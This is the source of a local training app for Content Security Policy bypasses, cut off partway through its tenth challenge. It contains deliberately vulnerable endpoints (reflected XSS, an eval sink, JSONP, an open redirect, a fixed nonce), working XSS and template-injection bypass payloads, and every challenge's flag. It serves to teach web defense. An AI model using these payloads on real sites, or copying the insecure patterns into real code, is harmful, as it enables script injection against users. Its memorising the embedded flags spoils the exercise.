#!/usr/bin/env python3
"""
CSP Bypass Lab — local, self-contained, 13 challenges.

Run:  python3 lab.py
Then open:  http://localhost:8000

Two servers are started in one process:
  * main app  -> http://localhost:8000   (default app origin)
  * fake CDN  -> http://localhost:8001   (third-party origin allowlisted by some challenges)

Only bind to 127.0.0.1. Several endpoints are intentionally vulnerable (open redirect,
JSONP, reflected XSS, eval, ...). This is a teaching lab, not production code.
"""

import base64
import html
import json
import os
import re
import secrets
import sys
import threading
import time
import urllib.parse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

ROOT = os.path.dirname(os.path.abspath(__file__))
MAIN_PORT = 8000
CDN_PORT = 8001

APP_LOCAL = f"http://localhost:{MAIN_PORT}"
CDN = f"http://localhost:{CDN_PORT}"
CDN_SP = f"http://localhost:{CDN_PORT} http://127.0.0.1:{CDN_PORT}"
TRUSTED_SP = f"http://localhost:{MAIN_PORT}/trusted/ http://127.0.0.1:{MAIN_PORT}/trusted/"

STATIC_NONCE = "hardcoded-nonce-2026"
PIN = "4821"

# One humorous leetspeak flag per challenge. Flags live ONLY on the server: they are
# never sent on page load and never stored in a cookie. A JS exploit must prove in-page
# execution to /api/prove with a per-session canary (see CANARIES) before the server
# releases the flag to that payload. Correct flags are verified by /api/check.
FLAGS = {
    "01": "401EG{r3p0r7_0nly_15_ju57_4_rum0r}",
    "02": "401EG{1nl1n3_15_f1n3_wh47_c0uld_g0_wr0ng}",
    "03": "401EG{m37a_c5p_4lw4y5_4rr1v35_l47e}",
    "04": "401EG{3v4l_15_ju57_c0d3_w17h_7ru57_155u35}",
    "05": "401EG{d474_ur1_1_h4rdly_kn3w_ur1}",
    "06": "401EG{7ru57_7h3_cdn_17_w1ll_c4ll_y0u_b4ck}",
    "07": "401EG{4ngul4r_1_6_9_5_15_4_54ndb0x_w17h0u7_7h3_54nd}",
    "08": "401EG{p47h5_4r3_5ugg3571v3_4f73r_4_r3d1r3c7}",
    "09": "401EG{5elf_15_j50np_w17h_b3n3f175}",
    "10": "401EG{7h3_n0nc3_15_v4l1d_7h3_l0c4710n_15_n07}",
    "11": "401EG{4_n0nc3_7h47_n3v3r_ch4ng35_15_ju57_4_p455w0rd}",
    "12": "401EG{7ru57_m3_7ru57_y0u_7ru57_7h3_g4dg37}",
    "13": "401EG{y0ur_p1n_15_5p34k1ng_1n_53l3c70r5}",
}

GIF = base64.b64decode("R0lGODlhAQABAIAAAAAAAP///ywAAAAAAQABAAACAUwAOw==")
JSONP_CALLBACK_RE = re.compile(r"^[A-Za-z_$][A-Za-z0-9_$.]*$")

LOCK = threading.Lock()
SOLVED = {}   # challenge id -> timestamp
LEAKS = []    # list of {"time": float, "query": str, "d": str|None}
CANARIES = {}  # (sid, cid) -> canary token issued to that browser session for that challenge
PROVEN = set()  # (sid, cid) sessions that proved exploit execution server-side
PROVE_CIDS = {cid for cid in FLAGS if cid not in ("06", "08", "09", "13")}

CHALLENGES = [
    {
        "id": "01", "title": "Report-Only is not enforced", "diff": "Easy",
        "summary": "A strict-looking policy is sent as Content-Security-Policy-Report-Only. Nothing is blocked.",
    },
    {
        "id": "02", "title": "unsafe-inline", "diff": "Easy",
        "summary": "script-src allows 'unsafe-inline'. Classic inline XSS just runs.",
    },
    {
        "id": "03", "title": "Meta CSP applied too late", "diff": "Easy",
        "summary": "The CSP is delivered in a <meta> tag placed after your injected input in <head>.",
    },
    {
        "id": "04", "title": "unsafe-eval", "diff": "Easy",
        "summary": "Inline scripts are blocked, but the app evaluates your input with eval() and the policy allows 'unsafe-eval'.",
    },
    {
        "id": "05", "title": "data: URI scripts", "diff": "Easy",
        "summary": "script-src includes data:, so a <script> can load its code from a data: URL.",
    },
    {
        "id": "06", "title": "JSONP on an allowlisted CDN", "diff": "Medium",
        "summary": "script-src trusts a third-party CDN that hosts a JSONP endpoint with no callback restriction.",
    },
    {
        "id": "07", "title": "AngularJS CSTI from the allowlisted CDN", "diff": "Medium",
        "summary": "The allowlisted CDN hosts AngularJS 1.6.9. Load it and inject an Angular expression template.",
    },
    {
        "id": "08", "title": "Path allowlist + open redirect", "diff": "Hard",
        "summary": "Only /trusted/ scripts are allowed on this origin. /trusted/go is an open redirect to a same-origin JSONP endpoint.",
    },
    {
        "id": "09", "title": "'self' + same-origin JSONP", "diff": "Easy",
        "summary": "script-src 'self' allows any same-origin URL that returns JavaScript — here a JSONP API.",
    },
    {
        "id": "10", "title": "base-uri missing: hijack a nonce'd relative script", "diff": "Hard",
        "summary": "Per-response nonce + strict-dynamic, but no base-uri. The page has a relative nonce'd script after your injection point.",
    },
    {
        "id": "11", "title": "Hardcoded / reused nonce", "diff": "Medium",
        "summary": "The nonce is identical in every response, so anyone can attach it to an inline script.",
    },
    {
        "id": "12", "title": "strict-dynamic gadget", "diff": "Hard",
        "summary": "No host allowlist at all — only a nonce + strict-dynamic. A trusted loader turns ?widget= into a <script>.",
    },
    {
        "id": "13", "title": "Blind CSS exfiltration", "diff": "Hard",
        "summary": "No JavaScript needed. Inject CSS that asks yes/no questions about a secret attribute and leaks it via CDN requests.",
    },
]


# --------------------------------------------------------------------------- state

def is_solved(cid):
    with LOCK:
        return cid in SOLVED


def mark_solved(cid):
    with LOCK:
        SOLVED.setdefault(str(cid), time.time())


def status_json():
    with LOCK:
        return {"solved": {k: True for k in SOLVED}}


def reset_state():
    with LOCK:
        SOLVED.clear()
        LEAKS.clear()
        CANARIES.clear()
        PROVEN.clear()


def cookie_value(cookie_header, name):
    for part in (cookie_header or "").split(";"):
        part = part.strip()
        if part.startswith(name + "="):
            return part[len(name) + 1:]
    return ""


def sid_from_cookie(cookie_header):
    sid = cookie_value(cookie_header, "lab_sid")
    return sid if re.fullmatch(r"[0-9a-f]{32}", sid or "") else ""


def canary_for(sid, cid):
    key = (sid, cid)
    with LOCK:
        if key not in CANARIES:
            CANARIES[key] = secrets.token_hex(16)
        return CANARIES[key]


# --------------------------------------------------------------------------- html helpers

def esc(s):
    return html.escape(str(s), quote=True)


def one(params, key, default=""):
    vals = params.get(key)
    return vals[0] if vals else default


def code_block(text):
    return '<pre class="code">' + esc(text) + '</pre>'


def ol(items):
    return "<ol>" + "".join(f"<li>{x}</li>" for x in items) + "</ol>"


def ul(items):
    return "<ul>" + "".join(f"<li>{x}</li>" for x in items) + "</ul>"


def target_form(param, value="", label="Query", placeholder="Enter a value or payload…", action=""):
    return (
        '<form class="lab-form" method="get" action="' + esc(action) + '">'
        '<label for="lab-input">' + esc(label) + '</label>'
        '<div class="row">'
        '<input id="lab-input" type="text" name="' + esc(param) + '" value="' + esc(value) + '" '
        'placeholder="' + esc(placeholder) + '" autocomplete="off" spellcheck="false">'
        '<button type="submit">Run</button>'
        '</div></form>'
    )


def output_box(cid, inner, suffix=""):
    return (
        '<div class="browser">'
        '<div class="browser-url">/ch/' + esc(cid) + '/' + esc(suffix) + '</div>'
        '<div class="target-out">' + inner + '</div>'
        '</div>'
    )


def echo_target(q, extra_after="", cid="", suffix="?q=…"):
    inner = q if q else '<span class="muted">(waiting for input — open Show Inst to get the payload)</span>'
    return (
        target_form("q", q, "Query (reflected raw into the page)")
        + output_box(cid, '<span class="out-label">Result</span> ' + inner, suffix)
        + extra_after
    )


def q_link(cid, param, value, prefix=""):
    return f"{prefix}/ch/{cid}/?{param}={urllib.parse.quote(str(value), safe='')}"


def prove_js(cid):
    # Wait for lab.js to fetch this session's canary, then prove in-page execution.
    return (
        "(async()=>{for(let i=0;i<50;i++){const t=document.documentElement.dataset.labCanary;"
        "if(t)break;await new Promise(r=>setTimeout(r,100))}"
        "const t=document.documentElement.dataset.labCanary;"
        "const r=await fetch('/api/prove',{method:'POST',headers:{'Content-Type':'application/json'},"
        "body:JSON.stringify({c:'" + str(cid) + "',t})});"
        "const d=await r.json();alert(d.flag||'prove failed')})()"
    )


def locked_inst_hint(cid):
    if cid in ("06", "08", "09"):
        body = (
            "This challenge blocks inline scripts, but its JSONP endpoint runs attacker-chosen "
            "callback code in this page. Load the allowed JSONP endpoint from this challenge with "
            "a callback such as <code>alert</code> — the endpoint hands the flag to that callback "
            "only for requests coming from this challenge page (no flag cookie is ever set)."
        )
    elif cid == "13":
        body = (
            "No JavaScript needed. Leak the secret PIN one digit at a time with CSS attribute "
            "selectors and CDN requests. When the full 4-digit PIN reaches the leak log, your "
            "session is marked as proven server-side and the flag is revealed on the "
            "<a href=\"/leaks\">leak log</a>."
        )
    else:
        body = (
            "To capture the flag, get JavaScript execution in this challenge and prove it to "
            "<code>/api/prove</code> with this session's canary "
            "(<code>document.documentElement.dataset.labCanary</code>, fetched by the lab UI on "
            "page load). A correct proof releases the flag to your payload — there is no flag "
            "cookie to copy:"
            + code_block(prove_js(cid))
        )
    return '<div class="locked-note"><strong>🔒 Solution locked.</strong> Submit the correct flag to unlock the full ' \
           'step-by-step payload.</div><p class="hint">' + body + '</p>'


def flag_card_hint(cid):
    if cid == "13":
        return (
            "Leak the full 4-digit PIN to the CDN <code>/leak</code> endpoint. The full leak marks "
            "your session proven server-side and reveals the flag on the "
            "<a href=\"/leaks\">leak log</a> — open it in this browser, read the flag there, then "
            "paste it below to verify it and mark the challenge solved. No flag cookie is ever set."
        )
    if cid in ("06", "08", "09"):
        return (
            "Once your JSONP payload executes on this page, the callback is handed the flag "
            "directly (no flag cookie is ever set). Read it from the alert/output, then paste it "
            "below to verify it and mark the challenge solved."
        )
    return (
        "The flag lives only on the server — there is nothing to copy from cookies or page source. "
        "Once your exploit runs JavaScript in this page, have it call <code>/api/prove</code> "
        "(<code>POST</code> JSON <code>&#123;\"c\":\"" + esc(cid) + "\",\"t\":canary&#125;</code>) with this "
        "session's canary (<code>document.documentElement.dataset.labCanary</code>). A correct proof "
        "releases the flag to your payload; then paste it below to verify and mark solved."
    )


def inst(why, steps=None, payload=None, payload_label="Payload", try_url=None,
         try_label="Run this payload", note=None, extra=None):
    parts = [f'<p class="why">{why}</p>']
    if steps:
        parts.append(ol(steps))
    if payload is not None:
        head = '<div class="payload-head"><span>' + esc(payload_label) + '</span>'
        if try_url:
            head += '<a class="btn try" href="' + esc(try_url) + '">' + esc(try_label) + '</a>'
        head += '</div>'
        parts.append(head + code_block(payload))
    if note:
        parts.append(f'<div class="note">{note}</div>')
    if extra:
        parts.append(extra)
    return {"why": f'<p class="why">{why}</p>', "full": "".join(parts)}


def shell(*, cid, title, diff, summary, learn, policy_display, inst_html, target_html,
          extra_head="", meta_csp="", head_scripts="", link_prefix="",
          policy_label="Policy enforced on this page"):
    solved = is_solved(cid)
    banner_hidden = "" if solved else " hidden"
    pill_cls = "pill solved" if solved else "pill"
    pill_text = "SOLVED ✅" if solved else "Not solved"
    if isinstance(inst_html, dict):
        if solved:
            inst_body = inst_html["full"]
            inst_summary = "Show Inst"
            inst_cls = "inst card"
        else:
            inst_body = inst_html["why"] + locked_inst_hint(cid)
            inst_summary = "Show Inst (locked 🔒)"
            inst_cls = "inst card locked"
    else:
        inst_body = inst_html
        inst_summary = "Show Inst"
        inst_cls = "inst card"
    banner_text = ("✅ Solved — nice work! Show Inst contains the full explanation and payload."
                   if solved else "✅ Solved — nice work! Reload to unlock the full Show Inst.")
    flag_hint = flag_card_hint(cid)
    return f"""<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>CSP Lab · Challenge {esc(cid)} — {esc(title)}</title>
<link rel="stylesheet" href="/static/lab.css">
{extra_head}
{meta_csp}
{head_scripts}
</head>
<body>
<header class="topbar">
  <a class="brand" href="{esc(link_prefix)}/">🧪 CSP Lab</a>
  <div class="meta">
    <span class="badge diff-{esc(diff.lower())}">{esc(diff)}</span>
    <span id="solved-pill" class="{pill_cls}">{pill_text}</span>
  </div>
</header>
<main class="wrap">
  <section class="card brief">
    <div class="crumbs"><a href="{esc(link_prefix)}/">← Dashboard</a> <span>/</span> Challenge {esc(cid)}</div>
    <h1>{esc(title)}</h1>
    <p class="lede">{esc(summary)}</p>
    <p class="learn"><strong>Learn:</strong> {esc(learn)}</p>
    <div class="policy">
      <span>{esc(policy_label)}</span>
      <pre>{esc(policy_display)}</pre>
    </div>
    <div id="solved-banner" class="solved-banner"{banner_hidden}>{banner_text}</div>
  </section>
  <details class="{inst_cls}">
    <summary>{inst_summary}</summary>
    <div class="inst-body">{inst_body}</div>
  </details>
  <section class="app card">
    <div class="app-bar"><span class="dot"></span><span>Target app</span><span class="url">/ch/{esc(cid)}/</span></div>
    <div class="app-body">{target_html}</div>
  </section>
  <section class="card flag-card" id="flag-card">
    <h2>🚩 Capture the flag</h2>
    <p class="hint">{flag_hint}</p>
    <form id="flag-form" class="lab-form flag-form" data-cid="{esc(cid)}">
      <label for="flag-input">Challenge {esc(cid)} flag (format <code>401EG&#123;...&#125;</code>)</label>
      <div class="row">
        <input id="flag-input" type="text" name="flag" placeholder="401EG&#123;...&#125;" autocomplete="off" spellcheck="false" autocapitalize="off">
        <button type="submit">Check flag</button>
      </div>
    </form>
    <p id="flag-result" class="flag-result" role="status" aria-live="polite"></p>
  </section>
</main>
</body>
</html>"""


def header_policy(policy):
    """Display string for an HTTP header policy."""
    return "Content-Security-Policy: " + policy


# --------------------------------------------------------------------------- challenge builders

def build_01(params, host):
    q = one(params, "q")
    policy = "default-src 'self'; script-src 'none'; img-src 'self'; connect-src 'self'"
    payload = f"<script>{prove_js('01')}</script>"
    inst_html = inst(
        why="The policy is sent as <code>Content-Security-Policy-<b>Report-Only</b></code>. Browsers only "
            "<i>report</i> violations to the console/report-uri — they <b>never block anything</b>. Teams enable "
            "Report-Only while testing a policy and sometimes ship it to production by mistake.",
        steps=[
            "Look at the policy line: the header name ends with <code>-Report-Only</code>.",
            "Fire any ordinary inline XSS payload that claims the flag with <code>/api/prove</code>. It executes "
            "normally, even though the console shows a CSP violation report.",
        ],
        payload=payload,
        try_url=q_link("01", "q", payload),
        note="Open DevTools → Console after clicking: you will see a violation <i>report</i> for the inline script, "
             "but the flag alert already fired. Report-Only is "
             "telemetry, not enforcement.",
    )
    target = echo_target(q, cid="01")
    return ({"Content-Security-Policy-Report-Only": policy}, shell(
        cid="01", title="Report-Only is not enforced", diff="Easy",
        summary="The search page reflects your input raw into HTML. The CSP header looks strict — but it only reports.",
        learn="Content-Security-Policy-Report-Only never blocks anything.",
        policy_display=header_policy(policy) + "   ← note: Report-Only",
        inst_html=inst_html, target_html=target,
        head_scripts='<script src="/static/lab.js?c=01"></script>'))


def build_02(params, host):
    q = one(params, "q")
    policy = "default-src 'self'; script-src 'self' 'unsafe-inline'; img-src 'self'; connect-src 'self'"
    payload = f"<script>{prove_js('02')}</script>"
    inst_html = inst(
        why="<code>script-src</code> contains <code>'unsafe-inline'</code> and there is <b>no nonce, hash or "
            "<code>'strict-dynamic'</code></b> in the policy. Inline scripts and inline event handlers are allowed.",
        steps=[
            "Confirm the policy says <code>'unsafe-inline'</code> and has no nonce/hash/strict-dynamic.",
            "Inject a plain inline script that calls <code>/api/prove</code> (or an inline event handler such as "
            "<code>&lt;img src=x onerror=\"…\"&gt;</code>).",
        ],
        payload=payload,
        try_url=q_link("02", "q", payload),
        note="CTF trap: if the policy also contained a <code>'nonce-…'</code>, a hash, or <code>'strict-dynamic'</code>, "
             "browsers would <b>silently ignore</b> <code>'unsafe-inline'</code>. Always check for a nonce first. "
             "Other inline vectors: <code>&lt;img src=x onerror=\"…\"&gt;</code>, <code>&lt;svg onload=…&gt;</code>.",
    )
    target = echo_target(q, cid="02")
    return ({"Content-Security-Policy": policy}, shell(
        cid="02", title="unsafe-inline", diff="Easy",
        summary="The search page reflects your input raw into HTML, and the policy permits inline script.",
        learn="'unsafe-inline' allows classic inline XSS — unless a nonce/hash/strict-dynamic overrides it.",
        policy_display=header_policy(policy),
        inst_html=inst_html, target_html=target,
        head_scripts='<script src="/static/lab.js?c=02"></script>'))


def build_03(params, host):
    name = one(params, "name")
    policy = "default-src 'self'; script-src 'self'; img-src 'self'; connect-src 'self'"
    payload = f'"><script>{prove_js("03")}</script>'
    inst_html = inst(
        why="A CSP delivered in <code>&lt;meta http-equiv=\"Content-Security-Policy\"&gt;</code> only applies to "
            "content the browser parses <b>after</b> that meta tag. This app prints your name into "
            "<code>&lt;meta name=\"description\" content=\"Welcome, …\"&gt;</code> in <code>&lt;head&gt;</code>, "
            "<b>before</b> its own CSP meta tag.",
        steps=[
            "Because the reflection happens inside an HTML attribute before the CSP meta, break out of the attribute: "
            "send <code>\"&gt;</code> followed by a script.",
            "The injected script is parsed and executes before the browser reaches the CSP meta tag below it, so the policy "
            "never had a chance to apply.",
        ],
        payload=payload,
        try_url=q_link("03", "name", payload),
        note="Meta-delivered CSP also cannot use <code>frame-ancestors</code>, <code>sandbox</code> or "
             "<code>report-uri</code>, and multiple headers/policies intersect. Best practice: send CSP as an HTTP "
             "response header. Here even a “strict” <code>script-src 'self'</code> was bypassed purely by tag ordering.",
    )
    target = (
        target_form("name", name, 'Display name — reflected inside <meta name="description"> in <head>, before the CSP <meta>')
        + output_box(
            "03",
            '<span class="out-label">Head metadata written by the app</span> '
            + ('&lt;meta name="description" content="Welcome, ' + esc(name) + '"&gt;'
               if name else '<span class="muted">(no name yet)</span>'),
            "?name=…",
        )
    )
    extra_head = (
        '<script src="/static/lab.js?c=03"></script>\n'
        '<meta name="description" content="Welcome, ' + name + '">'
    )
    meta_csp = '<meta http-equiv="Content-Security-Policy" content="' + esc(policy) + '">'
    return ({}, shell(
        cid="03", title="Meta CSP applied too late", diff="Easy",
        summary="The target app reflects your name into a <meta> description in <head> and then sets CSP with a <meta> tag right after it.",
        learn="A <meta> CSP only covers content parsed after it; inject before the tag and you are outside the policy.",
        policy_display='<meta http-equiv="Content-Security-Policy" content="' + policy + '">',
        policy_label="Policy delivered via <meta> (no HTTP header)",
        inst_html=inst_html, target_html=target,
        extra_head=extra_head, meta_csp=meta_csp, head_scripts=""))


def build_04(params, host):
    code = one(params, "code")
    policy = "default-src 'self'; script-src 'self' 'unsafe-eval'; img-src 'self'; connect-src 'self'"
    payload = prove_js("04") + ";"
    inst_html = inst(
        why="Inline <code>&lt;script&gt;</code> tags are blocked (no <code>'unsafe-inline'</code>), but "
            "<code>script-src</code> allows <code>'unsafe-eval'</code>. This app has a debug calculator that passes the "
            "<code>?code=</code> parameter straight to <code>eval()</code>.",
        steps=[
            "The vulnerability is the eval sink, not HTML injection: the app itself evaluates your string.",
            "With <code>'unsafe-eval'</code> in the policy, <code>eval()</code>, <code>new Function()</code> and string "
            "arguments to <code>setTimeout</code>/<code>setInterval</code> are all allowed to run attacker JavaScript.",
        ],
        payload=payload,
        try_url=q_link("04", "code", payload),
        note="Alternatives that also work here: <code>Function(\"…\")()</code>, <code>setTimeout(\"…\", 0)</code>, "
             "<code>eval(atob('…'))</code>. On a page without <code>'unsafe-eval'</code>, those calls throw a CSP error. "
             "Also note: this challenge has no HTML injection at all — CSP only restricts execution, it does not fix "
             "dangerous sinks like eval.",
    )
    target = (
        '<p class="hint">Insecure debug calculator: reads <code>?code=</code> on load and runs it through '
        '<code>eval()</code>.</p>'
        + target_form("code", code, "Expression to evaluate", placeholder="e.g. 2 + 2")
        + output_box("04", '<span class="out-label">eval() result</span> <span id="calc-out">'
                     + (esc(code) if code else "—") + '</span>', "?code=…")
        + '<script src="/ch/04/app.js"></script>'
    )
    return ({"Content-Security-Policy": policy}, shell(
        cid="04", title="unsafe-eval", diff="Easy",
        summary="Inline scripts are blocked, but the app evals your input and the policy allows 'unsafe-eval'.",
        learn="'unsafe-eval' turns eval()/Function()/setTimeout(string) into a direct JS execution primitive.",
        policy_display=header_policy(policy),
        inst_html=inst_html, target_html=target,
        head_scripts='<script src="/static/lab.js?c=04"></script>'))


def build_05(params, host):
    q = one(params, "q")
    policy = "default-src 'self'; script-src 'self' data:; img-src 'self'; connect-src 'self'"
    payload = f'<script src="data:text/javascript,{prove_js("05")}"></script>'
    inst_html = inst(
        why="<code>script-src</code> includes the scheme <code>data:</code>. That means a script element may load its "
            "entire code from a <code>data:</code> URL, which is attacker-controlled.",
        steps=[
            "Inject a script tag whose <code>src</code> is a <code>data:text/javascript,...</code> URL containing your code.",
            "The browser checks the script's source against the policy, sees <code>data:</code> is allowed, and executes it.",
        ],
        payload=payload,
        try_url=q_link("05", "q", payload),
        note="Lots of policies accidentally allow <code>data:</code> for images or fonts and then also add it to "
             "<code>script-src</code> (or use a wildcard <code>*</code> / <code>https:</code>). "
             "The code can be URL-encoded if needed: <code>data:text/javascript,alert(1)</code> or base64 with "
             "<code>;base64,</code>.",
    )
    target = echo_target(q, cid="05")
    return ({"Content-Security-Policy": policy}, shell(
        cid="05", title="data: URI scripts", diff="Easy",
        summary="The search page reflects your input raw into HTML and script-src includes data:.",
        learn="data: in script-src lets you load attacker JS from a data: URL.",
        policy_display=header_policy(policy),
        inst_html=inst_html, target_html=target,
        head_scripts='<script src="/static/lab.js?c=05"></script>'))


def build_06(params, host):
    q = one(params, "q")
    policy = "default-src 'self'; script-src 'self' " + CDN_SP + "; img-src 'self'; connect-src 'self'"
    payload = f'<script src="{CDN}/jsonp?callback=alert"></script>'
    inst_html = inst(
        why="The host allowlist includes the third-party CDN <code>http://localhost:8001</code>. That CDN exposes a "
            "JSONP endpoint (<code>/jsonp?callback=NAME</code>) that wraps its JSON in an arbitrary JavaScript "
            "callback name. JSONP is executable JavaScript served from an origin the policy trusts.",
        steps=[
            "Inspect the allowlisted origins: any third-party origin is part of your attack surface (JSONP, libraries, "
            "analytics, user content).",
            "Load the allowlisted origin directly (the lab CDN lists its endpoints) and find <code>/jsonp?callback=</code>.",
            "Inject a script tag pointing at the JSONP URL. The browser sees a script from an allowed host and runs it; "
            "the response calls your callback with the flag when requested from this challenge page.",
        ],
        payload=payload,
        try_url=q_link("06", "q", payload),
        note="Real-world versions: Google/Facebook/analytics JSONP endpoints, callback parameters on allowlisted "
             "domains, or JSONP on <code>*.googleapis.com</code>. Try <code>?callback=alert</code> to see the raw JSON "
             "passed to alert. A JSONP endpoint that reflects the callback with minimal validation is a full XSS "
             "primitive on every site that allowlists it — host allowlists are only as strong as the weakest script "
             "hosted on those origins.",
    )
    target = echo_target(q, cid="06")
    return ({"Content-Security-Policy": policy}, shell(
        cid="06", title="JSONP on an allowlisted CDN", diff="Medium",
        summary="script-src trusts the third-party CDN at localhost:8001, which hosts a JSONP endpoint.",
        learn="Allowlisted hosts can serve attacker-executable JS (JSONP, user uploads, insecure libraries).",
        policy_display=header_policy(policy),
        inst_html=inst_html, target_html=target,
        head_scripts='<script src="/static/lab.js?c=06"></script>'))


def build_07(params, host):
    q = one(params, "q")
    policy = f"script-src 'self' {CDN_SP} 'unsafe-eval'; img-src 'self'; connect-src 'self'"
    payload = f"""<script src="{CDN}/angular.min.js"></script>
<div ng-app>{{{{constructor.constructor("{prove_js('07')}")()}}}}</div>"""
    inst_html = inst(
        why="The allowlist trusts the CDN at <code>localhost:8001</code>, and that CDN hosts <b>AngularJS 1.6.9</b> "
            "(<code>/angular.min.js</code>). Any HTML you inject is compiled by Angular if it lands in an "
            "<code>ng-app</code> subtree, so Angular expressions in <code>{{ }}</code> become a script injection "
            "primitive (client-side template injection). AngularJS 1.6 removed its expression sandbox, and the policy "
            "here also has <code>'unsafe-eval'</code>, so the classic <code>constructor.constructor</code> escape "
            "reaches the <code>Function</code> constructor and runs arbitrary JS.",
        steps=[
            "Notice the app does not load Angular itself — but the CDN hosts it and the security policy trusts the CDN.",
            "Inject a script tag loading Angular from the CDN, plus an <code>ng-app</code> element containing an Angular "
            "expression. Both are part of the initial HTML parse, so Angular bootstraps on DOMContentLoaded.",
            "The expression <code>{{constructor.constructor(\"…\")()}}</code> evaluates in the Angular scope: "
            "<code>constructor</code> resolves to Object, its <code>constructor</code> is Function, and calling it with "
            "a string executes that JavaScript — here the string calls <code>/api/prove</code>.",
        ],
        payload=payload,
        try_url=q_link("07", "q", payload),
        note="Key idea: allowing a broad CDN allowlist often means allowing every JS framework hosted there. If the "
             "app already includes Angular, you only need the <code>{{…}}</code> payload. Without <code>'unsafe-eval'</code>, "
             "the <code>Function</code> constructor is blocked by CSP, so Angular CSTI would need a different escape or a "
             "non-Function gadget. The takeaway: library gadgets on allowlisted origins are CSP bypasses.",
    )
    target = echo_target(q, cid="07")
    return ({"Content-Security-Policy": policy}, shell(
        cid="07", title="AngularJS CSTI from the allowlisted CDN", diff="Medium",
        summary="The allowlisted CDN hosts AngularJS 1.6.9. Load it and inject an Angular expression inside ng-app.",
        learn="Allowlisted CDNs host frameworks you can turn into JS execution (Angular CSTI, gadgets).",
        policy_display=header_policy(policy),
        inst_html=inst_html, target_html=target,
        head_scripts='<script src="/static/lab.js?c=07"></script>'))


def build_08(params, host):
    q = one(params, "q")
    policy = f"default-src 'self'; script-src {TRUSTED_SP}; img-src 'self'; connect-src 'self'"
    payload = '<script src="/trusted/go?to=/api/jsonp?callback=alert"></script>'
    blocked = '<script src="/api/jsonp?callback=alert"></script>'
    inst_html = inst(
        why="<code>script-src</code> only allows script URLs whose path starts with <code>/trusted/</code> on this origin "
            "(a path-based allowlist). The same origin also has a JSONP endpoint at <code>/api/jsonp</code>, but that "
            "path is not under <code>/trusted/</code>, so loading it directly is blocked. Inside the allowed path sits "
            "an <b>open redirect</b>: <code>/trusted/go?to=…</code> returns a 302 to any URL you give it. Per the CSP "
            "spec, <b>path matching is skipped once a URL has been redirected</b> — only scheme, host and port are "
            "re-checked. So an allowed URL that redirects to another path on the same origin is still treated as allowed.",
        steps=[
            "Try the obvious same-origin JSONP payload directly — the browser blocks it because <code>/api/jsonp</code> is "
            "not under the allowed path <code>/trusted/</code>.",
            "Find something under the allowed path that the server can be told to redirect to a different path: the open "
            "redirect <code>/trusted/go?to=/api/jsonp?callback=alert</code>.",
            "Inject a script whose src is the allowed redirect URL. The initial request matches the path allowlist; after "
            "the 302 to <code>/api/jsonp?callback=alert</code>, the redirect target is same-origin so it passes and the "
            "JSONP response executes with the flag.",
        ],
        payload=payload,
        try_url=q_link("08", "q", payload),
        extra=(
            '<div class="payload-head"><span>What fails (direct load, wrong path)</span></div>'
            + code_block(blocked)
        ),
        note="Why path allowlists are fragile: redirects skip path checks, and subtle URL normalisation bugs have "
             "historically existed. Also note the open redirect itself is a separate bug that becomes critical once "
             "chained with CSP. Prefer nonces/hashes over path allowlists; if you must use paths, make sure no open "
             "redirects or user-controlled files live under them.",
    )
    target = echo_target(q, cid="08")
    return ({"Content-Security-Policy": policy}, shell(
        cid="08", title="Path allowlist + open redirect", diff="Hard",
        summary="script-src allows only /trusted/ scripts on this origin, but /trusted/go is an open redirect to a same-origin JSONP endpoint.",
        learn="CSP path allowlists can be bypassed via redirects: the path component is ignored after a redirect.",
        policy_display=header_policy(policy),
        inst_html=inst_html, target_html=target,
        head_scripts='<script src="/trusted/lab.js?c=08"></script>'))


def build_09(params, host):
    q = one(params, "q")
    policy = "default-src 'self'; script-src 'self'; img-src 'self'; connect-src 'self'"
    payload = '<script src="/api/jsonp?callback=alert"></script>'
    inst_html = inst(
        why="<code>script-src 'self'</code> allows any script URL on the same origin. That is much broader than “my "
            "static bundle”: it includes every same-origin endpoint that can be made to return JavaScript. This app "
            "exposes a same-origin JSONP endpoint at <code>/api/jsonp?callback=</code>.",
        steps=[
            "‘self’ means the whole origin, including APIs, uploads and dynamic routes.",
            "Find a same-origin endpoint that returns attacker-influenced JavaScript — here the JSONP callback is "
            "reflected into the response.",
            "Inject a script tag pointing at that same-origin URL; the callback runs in the page origin and the "
            "challenge page's JSONP response hands back the flag.",
        ],
        payload=payload,
        try_url=q_link("09", "q", payload),
        note="Other common 'self' bypasses: JSONP APIs, user-uploaded files served with a JS-ish MIME type when "
             "<code>X-Content-Type-Options: nosniff</code> is missing, and same-origin scripts with gadgets. "
             "Try <code>?callback=console.log</code> to log the response in the console as well.",
    )
    target = echo_target(q, cid="09")
    return ({"Content-Security-Policy": policy}, shell(
        cid="09", title="'self' + same-origin JSONP", diff="Easy",
        summary="script-src 'self' allows any same-origin URL that returns JavaScript, including a JSONP API.",
        learn="'self' trusts the entire origin: API endpoints and JSONP included.",
        policy_display=header_policy(policy),
        inst_html=inst_html, target_html=target,
        head_scripts='<script src="/static/lab.js?c=09"></script>'))


def build_10(params, host):
    q = one(params, "q")
    nonce = secrets.token_hex(16)
    P = APP_LOCAL
    policy = f"script-src 'nonce-{nonce}' 'strict-dynamic'; img-src 'self'; connect-src 'self'"
    payload = f'<base href="{CDN}/">'
    inst_html = inst(
        why="The policy uses a fresh random nonce plus <code>'strict-dynamic'</code>, so inline injection without the "
            "nonce is dead. But the app has a legitimate external script at the end of the page: "
            "<code>&lt;script nonce=\"…\" src=\"assets/app.js\"&gt;&lt;/script&gt;</code> — a <b>relative URL</b> with "
            "a valid nonce attribute. The policy is missing <code>base-uri</code>, so a <code>&lt;base href&gt;</code> "
            "tag can change where relative URLs resolve. Browsers honour a <code>&lt;base&gt;</code> tag even when it "
            "is injected into <code>&lt;body&gt;</code>, for all elements parsed after it.",
        steps=[
            "You cannot guess the per-response nonce for your injected HTML, so try to <i>reuse</i> a nonce the page "
            "already has instead of forging one.",
            "Inject <code>&lt;base href=\"http://localhost:8001/\"&gt;</code> into the reflection, which sits before the "
            "footer script. The page's relative script URL <code>assets/app.js</code> now resolves to "
            "<code>http://localhost:8001/assets/app.js</code> — an evil script on the CDN.",
            "The <code>&lt;script&gt;</code> element still carries its valid nonce attribute, so the browser's nonce check "
            "passes and it loads the CDN script regardless of origin.",
        ],
        payload=payload,
        try_url=q_link("10", "q", payload, P),
        note="Defense: always add <code>base-uri 'none'</code> (or <code>base-uri 'self'</code>) to your CSP. The lab's "
             "own navigation links on this challenge are absolute so they keep working after your base tag hijacks the "
